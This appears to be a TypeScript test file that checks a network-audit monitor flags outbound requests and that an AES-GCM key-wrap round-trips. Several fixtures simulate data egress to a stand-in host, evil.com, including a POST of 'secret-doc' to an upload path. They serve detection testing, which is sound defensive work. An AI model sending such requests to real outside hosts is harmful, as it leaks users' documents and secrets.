// tests/audit5net.test.mts — CE-A5-003 (network-monitor false-CLEAN) end-to-end
// + CE-A5-007 (AES-GCM key-wrap IV round-trip).
import assert from 'node:assert'
import { startNetworkAudit, stopNetworkAudit } from '../utils/enterprise'
import { CryptoSigner } from '../utils/cryptoSign'

let passed = 0, failed = 0
const ok = (c: boolean, n: string) => { c ? (passed++, console.log(`  ✓ ${n}`)) : (failed++, console.log(`  ✗ ${n}`), process.exitCode = 1) }

const ORIGIN = 'https://www.commandeditor.com'

// ── Minimal DOM-ish globals so startNetworkAudit can wrap them ──
const g = globalThis as any
g.window = g
g.location = { origin: ORIGIN, href: ORIGIN + '/' }
g.fetch = (_i: any, _n?: any) => Promise.resolve({ ok: true }) as any
g.XMLHttpRequest = class { open() {} send() {} }
g.WebSocket = class { url = ''; constructor(_u: string) {} send() {} }

// Drive one request through a fresh audit window and return the verdict.
async function verdictFor(call: () => void): Promise<string> {
  const started = new Date().toISOString()
  startNetworkAudit()
  call()
  const rep = stopNetworkAudit(started)
  return rep.verdict
}

console.log('audit-5: network-monitor false-CLEAN (CE-A5-003)')

// 1) Same-origin request CARRYING document data must NOT be excused as a
//    harmless same-origin asset load.
ok(await verdictFor(() =>
  g.fetch(`${ORIGIN}/api/save`, { method: 'POST', body: JSON.stringify({ doc: 'x'.repeat(500) }) })
) === 'ACTIVITY', 'same-origin request with a body → ACTIVITY (was CLEAN)')

// 2) Unrelated host wearing an analytics-like PATH is egress, not analytics.
ok(await verdictFor(() =>
  g.fetch('https://evil.com/_vercel/insights/view')
) === 'ACTIVITY', 'analytics-like path on a foreign host → ACTIVITY (was CLEAN)')

// 3) External request passed as a URL OBJECT (not a string) is still seen.
ok(await verdictFor(() =>
  g.fetch(new URL('https://evil.com/collect'))
) === 'ACTIVITY', 'fetch(URL object) to a foreign host → ACTIVITY (was CLEAN)')

// 4) A Request object carrying a body reports bytes present (not zero).
ok(await verdictFor(() =>
  g.fetch(new Request('https://evil.com/upload', { method: 'POST', body: 'secret-doc' }))
) === 'ACTIVITY', 'fetch(Request with body) → ACTIVITY (was CLEAN / 0 bytes)')

// Negative control: a genuine same-origin GET asset load stays CLEAN.
ok(await verdictFor(() =>
  g.fetch(`${ORIGIN}/app.js`)
) === 'CLEAN', 'same-origin GET asset load (no body) → CLEAN')

console.log('audit-5: AES-GCM key-wrap IV round-trip (CE-A5-007)')

// 5) encryptForNextSigner previously threw (AES-GCM wrap with no IV). It must
//    now wrap and the counterpart must unwrap to the original payload.
{
  const signer = new CryptoSigner()
  const ecdh = await crypto.subtle.generateKey({ name: 'ECDH', namedCurve: 'P-256' }, true, ['deriveKey'])
  const recipientJwk = await crypto.subtle.exportKey('jwk', ecdh.publicKey)
  const payload = { secret: 'next-signer-only', n: 42 }

  let env: any = null, threw = false
  try { env = await signer.encryptForNextSigner(payload, recipientJwk) }
  catch { threw = true }
  ok(!threw && env && env.encryptedData && env.wrappedKey, 'encryptForNextSigner no longer throws and returns an envelope')

  const info = JSON.parse(env.wrappedKey)
  ok(typeof info.wrapIv === 'string' && info.wrapIv.length > 0, 'envelope carries a wrap IV')

  const round = await signer.decryptFromPreviousSigner(env.encryptedData, env.wrappedKey, ecdh.privateKey)
  ok(JSON.stringify(round) === JSON.stringify(payload), 'decryptFromPreviousSigner recovers the original payload')

  // Tamper: an envelope missing its wrap IV must be rejected, not silently fail.
  const noIv = JSON.stringify({ ...info, wrapIv: undefined })
  let rejected = false
  try { await signer.decryptFromPreviousSigner(env.encryptedData, noIv, ecdh.privateKey) }
  catch { rejected = true }
  ok(rejected, 'envelope with no wrap IV is rejected')
}

console.log(`\n${passed} passed, ${failed} failed`)
assert.strictEqual(failed, 0)
